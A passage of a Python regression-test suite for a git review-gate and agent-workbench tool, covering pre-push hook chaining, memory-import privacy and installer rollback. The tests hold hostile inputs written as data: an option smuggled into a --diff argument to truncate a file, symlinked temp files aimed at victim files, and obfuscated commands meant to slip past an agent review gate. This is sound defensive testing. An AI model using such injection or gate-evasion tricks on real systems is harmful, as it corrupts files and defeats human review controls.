 env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");cr_mod=_load_script("cr_r14",REPO/"bin"/"cross-review");wbs_mod=_load_script("wbs_r14",REPO/"bin"/"wb-status");arch_mod=_load_script("arch_r14",REPO/"bin"/"wb-archive-lab");bare=tp/"b14.git";repo=tp/"code"/"game";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text(".gitattributes -diff\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/".gitattributes").write_text(".gitattributes -diff\n*.lua -diff\n");_gac(repo,env,"attr update",".");_lbl14,dbody14=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+*.lua -diff" in dbody14;husky_sub=repo/".husky"/"_";husky_sub.mkdir(parents=True);_stub(repo/".husky"/"pre-push","#!/bin/sh\necho 'HUSKY_PARENT_REJECT' >&2\nexit 1\n");_stub(husky_sub/"pre-push",'#!/bin/sh\nexec "$(dirname -- "$0")/../pre-push" "$@"\n');_g(real_git,repo,env,"config","--local","core.hooksPath",str(husky_sub));assert _rc0([pp_bin,"install","--repo",str(repo)],env);(repo/".gitignore").write_text(".husky/\n");_gac(repo,env,"ignore local husky dir",".gitignore");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_hpush=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_hpush.returncode!=0 and "HUSKY_PARENT_REJECT" in r_hpush.stderr;outside_collide=tp/"code-game";outside_collide.mkdir();c_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));assert c_slug==_re.sub(r"[^A-Za-z0-9]","-",str(outside_collide.resolve()));c_mem=tp/".claude/projects"/c_slug/"memory";c_mem.mkdir(parents=True);(c_mem/"private_outside.md").write_text("---\nname: Outside\ntype: user\n---\nOUTSIDE_CODE_GAME_SECRET\n");r_imp=_run_t([mem_bin,"import","--apply"],env);assert r_imp.returncode==0 and "ambiguous" in r_imp.stderr.lower();mem_store=tp/".local/share/factorio-workbench/memory";all_m14="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "OUTSIDE_CODE_GAME_SECRET" not in all_m14;r_imp_map=_run_t([mem_bin,"import","--apply","--map",f"{c_slug}={repo}"],env);assert r_imp_map.returncode==0;all_m14_mapped="\n".join(p.read_text()for p in mem_store.glob("*.md"));assert "OUTSIDE_CODE_GAME_SECRET" in all_m14_mapped;gh_home=tp/"gh-switch-home";gh_d1=gh_home/"hooks-v1";gh_d2=gh_home/"hooks-v2";gh_d1.mkdir(parents=True);gh_d2.mkdir(parents=True);_stub(gh_d1/"pre-push","#!/bin/sh\necho 'USER_HOOK_V1'\n");_stub(gh_d2/"pre-push","#!/bin/sh\necho 'USER_HOOK_V2'\n");gh_env=dict(_env(gh_home),CODEX_HOME=str(gh_home/".codex"));_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d1)],gh_env)
 assert _rc0([str(REPO/"install.sh")],gh_env);_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d2)],gh_env);assert _rc0([str(REPO/"install.sh")],gh_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],gh_env);assert "USER_HOOK_V1" in(gh_d1/"pre-push").read_text()and not(gh_d1/"pre-push.wb-chained").exists();assert "USER_HOOK_V2" in(gh_d2/"pre-push").read_text()and not(gh_d2/"pre-push.wb-chained").exists();fsynced_dirs=[];orig_fdir=arch_mod.wbconf.fsync_dir
 def _rec_fdir(dp,strict=False):fsynced_dirs.append((str(dp),bool(strict)));return orig_fdir(dp,strict=strict)
 s14=tp/"s14-nested";(s14/"sub"/"deep").mkdir(parents=True);(s14/"sub"/"deep"/"f.txt").write_text("hi\n");d14=tp/"vault/Plans"/"d14-nested";old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st14");arch_mod.wbconf.fsync_dir=_rec_fdir
 try:assert arch_mod.main([str(s14),str(d14)])==0
 finally:
  arch_mod.wbconf.fsync_dir=orig_fdir
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert any(p.endswith("/sub/deep")and st for p,st in fsynced_dirs);fh_p=repo/".git"/"FETCH_HEAD"
 if fh_p.exists():fh_p.unlink()
 assert wbs_mod._fetch_age_label(str((repo/".git").resolve()),1_700_000_000.0)=="fetch age unknown"
def test_r15_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");cr_mod=_load_script("cr_r15",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r15",REPO/"bin"/"wb-archive-lab");wbrun_mod=_load_script("wbrun_r15",REPO/"bin"/"wb-run");wbs_mod=_load_script("wbs_r15",REPO/"bin"/"wb-status");sub_repo=tp/"submod-r15";_run_ok([real_git,"init","-q","-b","main",str(sub_repo)],env);_g(real_git,sub_repo,env,"config","user.email","t@e.c");_g(real_git,sub_repo,env,"config","user.name","T");(sub_repo/"sub.txt").write_text("v1\n");_gac(sub_repo,env,"sub v1",".");sub_oid1=_run_ok([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();(sub_repo/"sub.txt").write_text("v2\n");_g(real_git,sub_repo,env,"commit","-am","sub v2","-q");sub_oid2=_run_ok([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();bare=tp/"b15.git";repo=tp/"code"/"p15";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_g(real_git,repo,env,"config","user.email","t@e.c");_g(real_git,repo,env,"config","user.name","T");_g(real_git,repo,env,"config","diff.ignoreSubmodules","all");_g(real_git,repo,env,"remote","add","origin",str(bare));(repo/"vendor"/"sub").mkdir(parents=True);(repo/"lib.rs").write_text("pub fn x() -> i32 { 1 }\n");_g(real_git,repo,env,"add","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid1},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit A");_push_seed(repo,env,"main");payload_b=b"RELEASE_BINARY_V1\n";(repo/"app.bin").write_bytes(payload_b);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(payload_b).hexdigest()}  app.bin\n");(repo/"SHA256SUMS.asc").write_text("-----BEGIN PGP SIGNATURE-----\niQIzBAABCAAdFiEE...\n-----END PGP SIGNATURE-----\n");(repo/"SHA256SUMS.sig").write_bytes(b"\x00\x01DETACHED_SIG_BYTES\xff");(repo/"lib.rs").write_text("pub fn x() -> i32 { 2 }\n");_g(real_git,repo,env,"add","app.bin","SHA256SUMS","SHA256SUMS.asc","SHA256SUMS.sig","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid2},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit B");_lbl15,dbody15=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert sub_oid2[:12]in dbody15 and "+pub fn x() -> i32 { 2 }" in dbody15;_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);commit_a=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD~1"],env,capture_output=True,text=True).stdout.strip()
 _g(real_git,repo,env,"checkout","-q","-b","feat-rewind");(repo/"lib.rs").write_text("pub fn x() -> i32 { 3 }\n");_g(real_git,repo,env,"commit","-am","commit C","-q");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _run_t([rg_sh],env,input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}})).stdout=="";_run_ok([real_git,"--git-dir",str(bare),"update-ref","refs/heads/main",commit_a],env);rg_rew=_run_t([rg_sh],env,input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title rewound"}}));assert "deny" in rg_rew.stdout;s15=tp/"s15";s15.mkdir();(s15/"new.txt").write_text("NEW\n");d15=tp/"vault/Plans"/"d15";d15.mkdir(parents=True);(d15/"orig.txt").write_text("V1\n");old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st15")
 try:rc_inp=arch_mod.main([str(s15),str(d15),"--overwrite"],_before_publish_hook=lambda:(d15/"added_concurrently.txt").write_text("DO_NOT_LOSE\n"),)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert rc_inp==2;saved_conc=list((tp/"st15").rglob("added_concurrently.txt"))+list((tp/"vault").rglob("added_concurrently.txt"));assert any(p.read_text()=="DO_NOT_LOSE\n" for p in saved_conc);dang_hd=tp/"dangling-hooks";dang_hd.mkdir();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.path.islink(dang_hd/"pre-push.wb-chained");(dang_hd/"pre-push").unlink();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target-v2");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.readlink(dang_hd/"pre-push.wb-chained")=="/nonexistent/user/hook-target";assert os.readlink(dang_hd/"pre-push.wb-chained.2")=="/nonexistent/user/hook-target-v2";_wbv.uninstall_pre_push_hook_at(dang_hd);assert os.path.islink(dang_hd/"pre-push")and os.readlink(dang_hd/"pre-push")=="/nonexistent/user/hook-target-v2";rg_base=tp/"rgsub";rg_code=rg_base/"code";rg_collide=tp/"rgsub-code";rg_code.mkdir(parents=True);rg_collide.mkdir(parents=True);root_slug=_re.sub(r"[^A-Za-z0-9]","-",str(rg_code.resolve()));assert root_slug==_re.sub(r"[^A-Za-z0-9]","-",str(rg_collide.resolve()));rg_cmem=tp/"claude-rg"/root_slug/"memory";rg_cmem.mkdir(parents=True);(rg_cmem/"leak_global.md").write_text("---\nname: G\ntype: user\n---\nCOLLIDING_ROOT_GLOBAL_SECRET\n");r_rg_imp=_run_t([mem_bin,"import","--apply","--include-legacy-root-global","--claude-dir",str(tp/"claude-rg"),"--code-dir",str(rg_code)],env);assert r_rg_imp.returncode==0 and "ambiguous" in r_rg_imp.stderr.lower();mem_store=tp/".local/share/factorio-workbench/memory";all_m15="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "COLLIDING_ROOT_GLOBAL_SECRET" not in all_m15;contradict_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA"}','{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"llvmpipe"}',]);assert len(contradict_recs)==2;ok_adp,_=wbrun_mod.verify_adapter_records("bevy-vulkan",contradict_recs);assert not ok_adp;v_repo=tp/"exp-vault";(v_repo/"Log").mkdir(parents=True);(v_repo/"Projects").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(v_repo)],env);_setup_repo_cfg(v_repo,bare,env);_g(real_git,v_repo,env,"commit","--allow-empty","-q","-m","v");orig_ccr=wbs_mod._collect_common_refs;exp_dl=wbs_mod._Deadline(wbs_mod.time.perf_counter(),5000.0,deep=False)
 def _expire_after_refs(*a,**kw):res=orig_ccr(*a,**kw);exp_dl.deadline=0.0;return res
 wbs_mod._collect_common_refs=_expire_after_refs
 try:v_lines=wbs_mod.section_vault({"vault_dir":str(v_repo),"voice_profile":str(v_repo/"vp.md"),"recall_skip_pages":[]},{"vault-backup.timer":"inactive"},exp_dl)
 finally:wbs_mod._collect_common_refs=orig_ccr
 v_git_ln=next((ln for ln in v_lines if "git" in ln),"");assert "[deferred: use --deep]" in v_git_ln and "no upstream" not in v_git_ln
def test_r16_reg(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;a=_ec(c);d=REAL_GIT;_inst_ok(a);r=_lbin(c,"cross-review");s=_lbin(c,"wb-git-pre-push");l=str(c/".local/share/factorio-workbench/hooks"/"review-gate.sh");t=_load_script("cr_r16",REPO/"bin"/"cross-review");u=_load_script("arch_r16",REPO/"bin"/"wb-archive-lab");m=_load_script("wbrun_r16",REPO/"bin"/"wb-run");j=_load_script("inst_r16",REPO/"install.py");e=c/"s16";e.mkdir();(e/"new.txt").write_text("NEW\n");d16=c/"vault/Plans"/"d16";d16.mkdir(parents=True);(d16/"existing.txt").write_text("ORIG_V1\n");n,o,p=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(c/"vault"),str(c),str(c/"st16")
 try:v=u.main([str(e),str(d16),"--overwrite"],_after_scan_hook=lambda:(d16/"existing.txt").write_text("EDITED_DURING_SCAN\n"),)
 finally:
  if n is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=n
  if o is not None:os.environ["HOME"]=o
  if p is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=p
 assert v==2 and(d16/"existing.txt").read_text()=="EDITED_DURING_SCAN\n";f=c/"gap-hooks";f.mkdir();_stub(f/"pre-push.wb-chained.2","#!/bin/sh\necho OLD_ALLOW\nexit 0\n");_stub(f/"pre-push","#!/bin/sh\necho NEW_REJECT >&2\nexit 1\n");_wbv.install_pre_push_hook_at(f,s);assert(f/"pre-push.wb-chained.3").is_file()and not(f/"pre-push.wb-chained").exists();q=_wbv.discover_chained_pre_push_hooks(str(c),invoked_hook=str(f/"pre-push"));assert q and q[-1].name=="pre-push.wb-chained.3";k=c/"b16.git";b=c/"code"/"p16";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(k,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,k,a);(b/".gitattributes").write_text("build -diff\n");_stub(b/"build","#!/bin/sh\necho v1\n");_gac(b,a,"init",".");_push_seed(b,a,"main");_g(d,b,a,"checkout","-q","-b","develop");(b/"dev_only.rs").write_text("pub fn dev() {}\n");_gac(b,a,"dev advance","dev_only.rs");_push_seed(b,a,"develop");_g(d,b,a,"checkout","-q","main");(b/"main_a2.rs").write_text("pub fn a2() {}\n");_gac(b,a,"main A2","main_a2.rs");_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(d,b,a,"remote","set-head","origin","main");_g(d,b,a,"checkout","-q","-b","feat16","origin/main");_stub(b/"build","#!/bin/sh\necho SECRET_BUILD_STEP_V2\n");_gac(b,a,"update build script","build");ab,w=t.read_diff(str(b),"origin/main...HEAD");assert "+echo SECRET_BUILD_STEP_V2" in w;_stub_cdx_ok(c);assert _rc0([r,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);assert _run_t([l],a,input=json.dumps({"session_id":"s16","cwd":str(b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}})).stdout=="";_run_ok([d,"--git-dir",str(k),"symbolic-ref","HEAD","refs/heads/develop"],a);x=_run_t([l],a,input=json.dumps({"session_id":"s16","cwd":str(b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title stale-default"}}));assert "deny" in x.stdout;y=m.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.1"}','{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.2"}','{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}',]);z,aa=m.verify_adapter_records("bevy-vulkan",y);assert not z;h=c/"priv-cfg-dir";h.mkdir();g=h/"AGENTS.md";g.write_text("# Private Header\n");os.chmod(g,0o600);i=c/"symlink-victim.txt";i.write_text("UNTOUCHED\n")
 (h/f".AGENTS.md.{os.getpid()}.tmp").symlink_to(i);(h/f".AGENTS.md.rollback-{os.getpid()}.tmp").symlink_to(i);_x=os.umask(0o022)
 try:_l=j._snapshot_single_path(g);j._upsert_block(g,"workbench rule",dry=False);assert(g.lstat().st_mode&0o777)==0o600;j._restore_single_path(g,_l);assert(g.lstat().st_mode&0o777)==0o600
 finally:os.umask(_x)
 assert i.read_text()=="UNTOUCHED\n"
def test_r17_reg(tmp_path:Path):
 b=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;import wbverify as _wbv;env=_ec(b);c=REAL_GIT;_inst_ok(env);m=_lbin(b,"cross-review");e=_lbin(b,"wb-git-pre-push");g=str(b/".local/share/factorio-workbench/hooks"/"review-gate.sh");r=str(b/".local/share/factorio-workbench/hooks"/"memory-inject.py");s=_load_script("cr_r17",REPO/"bin"/"cross-review");t=_load_script("wbrun_r17",REPO/"bin"/"wb-run");n=b/"b17.git";a=b/"code"/"p17";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(n,env);_run_ok([c,"init","-q","-b","main",str(a)],env);_setup_repo_cfg(a,n,env);_stub(a/"build.so","#!/bin/sh\necho v1\n");_gac(a,env,"init",".");_push_seed(a,env,"main");_stub(a/"build.so","#!/bin/sh\necho EXECUTABLE_SO_SCRIPT_DELTA\n");_gac(a,env,"update build.so","build.so");z,u=s.read_diff(str(a),"origin/main...HEAD");assert "+echo EXECUTABLE_SO_SCRIPT_DELTA" in u;h="#!/bin/sh\necho 'USER_PERM_GATE_REJECT' >&2\nexit 1\n";(a/".git/hooks"/"pre-push").write_text(h);os.chmod(a/".git/hooks"/"pre-push",0o644);assert _rc0([e,"install","--repo",str(a),"--preserve-local-hooks"],env);(a/".git/hooks"/"pre-push").write_text(h);os.chmod(a/".git/hooks"/"pre-push",0o755);assert _rc0([e,"install","--repo",str(a),"--preserve-local-hooks"],env);_stub_cdx_ok(b);assert _rc0([m,"--reviewer","codex","--kind","code","--goal","g","--repo",str(a),"--diff","origin/main...HEAD"],env);o=_run_t([c,"-C",str(a),"push","origin","main"],env);assert o.returncode!=0 and "USER_PERM_GATE_REJECT" in o.stderr;(a/".git/hooks"/"pre-push").write_text(h);os.chmod(a/".git/hooks"/"pre-push",0o644);assert _rc0([e,"install","--repo",str(a),"--preserve-local-hooks"],env);assert _rc0([c,"-C",str(a),"push","origin","main"],env);assert _rc0([e,"uninstall","--repo",str(a)],env);assert((a/".git/hooks"/"pre-push").lstat().st_mode&0o111)==0;v=_run_t([g],env,input=json.dumps({"session_id":"s17","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"'g'h pr create --title t"}}));assert "deny" in v.stdout;_g(c,str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","HEAD:refs/heads/origin/main");(a/"m2.rs").write_text("pub fn b() {}\n");_gac(a,env,"main B","m2.rs");_g(c,str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(c,a,env,"fetch","-q","origin");_g(c,a,env,"checkout","-q","-b","feat-lit","origin/main");(a/"m3.rs").write_text("pub fn c() {}\n");_gac(a,env,"feat C","m3.rs");assert _rc0([m,"--reviewer","codex","--kind","code","--goal","g","--repo",str(a),"--diff","refs/remotes/origin/main...HEAD"],env)
 assert _run_t([g],env,input=json.dumps({"session_id":"s17","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title ok"}})).stdout=="";w=_run_t([g],env,input=json.dumps({"session_id":"s17","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base origin/main --title wrong-base"}}));assert "deny" in w.stdout;f=b/"vic17.txt";f.write_text("SAFE\n");d=b/"v-dir"/"Page.md";d.parent.mkdir();(d.parent/f".Page.md.{os.getpid()}.tmp").symlink_to(f);_wbvault._write_fsync_replace(d,b"hello\n");i=b/"hd17";i.mkdir();(i/f".pre-push.{os.getpid()}.tmp").symlink_to(f);_wbv.install_pre_push_hook_at(i,e);assert f.read_text()=="SAFE\n" and(f.lstat().st_mode&0o111)==0;p=b/"code"/"p17-two";_run_ok([c,"init","-q","-b","main",str(p)],env);j=b/"ov-mem17";j.mkdir();(j/"untagged_priv.md").write_text("---\nname: 'Priv'\ndescription: 'D'\ntype: feedback\ntriggers: 'cargo'\n---\nUNTAGGED_PRIVATE_LEAK\n")
 for r_cwd in(a,p):x=_run_t([r],dict(env,FACTORIO_WB_MEMORY_DIR=str(j)),input=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":f"m-{r_cwd.name}","cwd":str(r_cwd),"prompt":"run cargo test build"}));assert "UNTAGGED_PRIVATE_LEAK" not in x.stdout
 k=b/"orca-fail-home";l=k/".agents/skills"/"orca-cli"/"SKILL.md";l.parent.mkdir(parents=True);l.write_text("ORIG_USER_ORCA_SKILL\n");obin_d=b/"obin17";obin_d.mkdir();_stub(obin_d/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    p = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md'","    p.parent.mkdir(parents=True, exist_ok=True)","    p.write_text('PARTIAL_BROKEN_ORCA_WRITE\\n', encoding='utf-8')","    sys.exit(1)","sys.exit(0)","",]),);q=dict(_env(k),CODEX_HOME=str(k/".codex"),PATH=f"{obin_d}:{env['PATH']}");assert _rc0([str(REPO/"install.sh")],q);assert _run_c([str(REPO/"install.sh"),"check"],dict(q,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert l.read_text()=="ORIG_USER_ORCA_SKILL\n";y,_=t.verify_adapter_records("bevy-vulkan",[{"name":"GenericAdapter","device_type":"DiscreteGpu","backend":"Vulkan","driver":"Mesa","driver_info":"Mesa 24.2.0 (llvmpipe, LLVM 18)",}]);assert not y
def test_r18_reg(tmp_path):
 a=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc_clean;env=_ec(a);d=REAL_GIT;_inst_ok(env);q=_lbin(a,'cross-review');m=_lbin(a,'wb-git-pre-push');ag=str(a/'.local/share/factorio-workbench/hooks'/'review-gate.sh');ab=_load_script('cr_r18',REPO/'bin'/'cross-review');_p=_load_script('arch_r18',REPO/'bin'/'wb-archive-lab');g=_load_script('wbs_r18',REPO/'bin'/'wb-status');r=a/'b18.git';b=a/'code'/'p18';b.parent.mkdir(parents=True,exist_ok=True);_init_bare(r,env);_run_ok([d,'init','-q','-b','main',str(b)],env);_setup_repo_cfg(b,r,env);(b/'.gitattributes').write_text('*.sig -diff\n');_stub(b/'verify.sig','#!/bin/sh\necho v1\n');_gac(b,env,'init','.');_push_seed(b,env,'main')
 for _q in('gh 2>>errors.log pr create --title t','gh pr 2>&1 create --title t','gh <&0 pr create --title t'):ai=_run_t([ag],env,input=json.dumps({'session_id':'s18','cwd':str(b),'tool_name':'Bash','tool_input':{'command':_q}}));assert 'deny' in ai.stdout
 victim_out=a/'do-not-truncate.txt';victim_out.write_text('KEEP_INTACT\n');aj=_run_t([q,'--kind','code','--goal','g','--repo',str(b),f'--diff=--output={victim_out}','--dry-run'],env);assert aj.returncode!=0 and victim_out.read_text()=='KEEP_INTACT\n';_stub(b/'verify.sig','#!/bin/sh\necho EXEC_SIG_SCRIPT_V2\n');_gac(b,env,'update verify.sig','verify.sig');ap,ao=ab.read_diff(str(b),'origin/main...HEAD');assert '+echo EXEC_SIG_SCRIPT_V2' in ao
 if hasattr(os,'geteuid')and os.geteuid()!=0:
  s="#!/bin/sh\necho 'OWNER_EXEC_0700_REJECT' >&2\nexit 1\n";h=b/'.git/hooks'/'pre-push';h.write_text(s);os.chmod(h,1);assert _rc0([m,'install','--repo',str(b),'--preserve-local-hooks'],env);h.write_text(s);os.chmod(h,448);assert _rc0([m,'install','--repo',str(b),'--preserve-local-hooks'],env);_stub_cdx_ok(a);assert _rc0([q,'--reviewer','codex','--kind','code','--goal','g','--repo',str(b),'--diff','origin/main...HEAD'],env);t=_run_t([d,'-C',str(b),'push','origin','main'],env);assert t.returncode!=0 and 'OWNER_EXEC_0700_REJECT' in t.stderr;assert _rc0([m,'uninstall','--repo',str(b)],env);h.unlink(missing_ok=True)
  for al in(b/'.git/hooks').glob('pre-push.wb-chained*'):al.unlink()
 f=a/'u18-h';c=dict(_env(f),CODEX_HOME=str(f/'.codex'));assert _rc0([str(REPO/'install.sh')],c);u=str(f/'.local/bin'/'wb-git-pre-push');i=f/'code'/'unrelated-repo';i.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,'init','-q','-b','main',str(i)],c);_stub(i/'.git/hooks'/'pre-push.wb-chained','#!/bin/sh\nexit 1\n');n=f/'code'/'inc-repo';_run_ok([d,'init','-q','-b','main',str(n)],c);inc_hd=a/'inc-hooks-dir';inc_hd.mkdir();v=a/'inc-gitcfg';v.write_text(f'[core]\n\thooksPath = {inc_hd}\n');_g(d,n,c,'config','--local','include.path',str(v));assert _rc0([u,'install','--repo',str(n)],c);e=f/'code'/'wtcfg-repo';_run_ok([d,'init','-q','-b','main',str(e)],c);_g(d,e,c,'config','user.email','t@e.c');_g(d,e,c,'config','user.name','T');_g(d,e,c,'commit','--allow-empty','-q','-m','init');_g(d,e,c,'config','extensions.worktreeConfig','true');o=a/'wt-hooks-dir';o.mkdir();_g(d,e,c,'config','--worktree','core.hooksPath',str(o));assert _rc0([u,'install','--repo',str(e)],c);assert _rc0([str(REPO/'install.sh'),'uninstall'],c);assert not(i/'.git/hooks'/'pre-push').exists()and(i/'.git/hooks'/'pre-push.wb-chained').is_file();assert not(inc_hd/'pre-push').exists();assert not(o/'pre-push').exists();s18=a/'s18';s18.mkdir();(s18/'a.txt').write_text('1\n');j=a/'vault/Plans'/'d18';w,x,y=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(a/'vault'),str(a),str(a/'st18'))
 try:_y=_p.main([str(s18),str(j)],_after_scan_hook=lambda:(s18/'late_work.txt').write_text('LATE\n'))
 finally:
  if w is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=w
  if x is not None:os.environ['HOME']=x
  if y is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=y
 assert _y==2 and(not j.exists());k=a/'wt-dist18';(k/'dist').mkdir(parents=True);(k/'dist'/'out.zip').write_bytes(b'ZIP_DATA_18');ac=_wbc_clean.inspect_unique_dist_artifacts(k,None);am,af,ad=_wbc_clean.preserve_dist_artifacts(k,ac,a/'pres18');assert am and(not ad)and((a/'pres18'/'dist'/'out.zip').read_bytes()==b'ZIP_DATA_18');l=a/'oh18';ob18=a/'ob18';ob18.mkdir();_stub(ob18/'orca',NL.join(['#!/usr/bin/env python3','import os, sys','from pathlib import Path',"if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    d = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli'",'    d.mkdir(parents=True, exist_ok=True)',"    (d / 'SKILL.md').write_text('BROKEN\\n', encoding='utf-8')","    (d / 'concurrent_user_note.md').write_text('KEEP_ME\\n', encoding='utf-8')",'    sys.exit(1)','sys.exit(0)','']));ae=dict(_env(l),CODEX_HOME=str(l/'.codex'),PATH=f"{ob18}:{env['PATH']}");assert _rc0([str(REPO/'install.sh')],ae);assert(l/'.agents/skills'/'orca-cli'/'concurrent_user_note.md').read_text()=='KEEP_ME\n';assert not(l/'.agents/skills'/'orca-cli'/'SKILL.md').exists();p=a/'many-refs-git';z=p/'refs'/'heads';z.mkdir(parents=True);(p/'HEAD').write_text('ref: refs/heads/b0\n')
 for idx_r in range(2000):(z/f'b{idx_r}').write_text('a'*40+'\n')
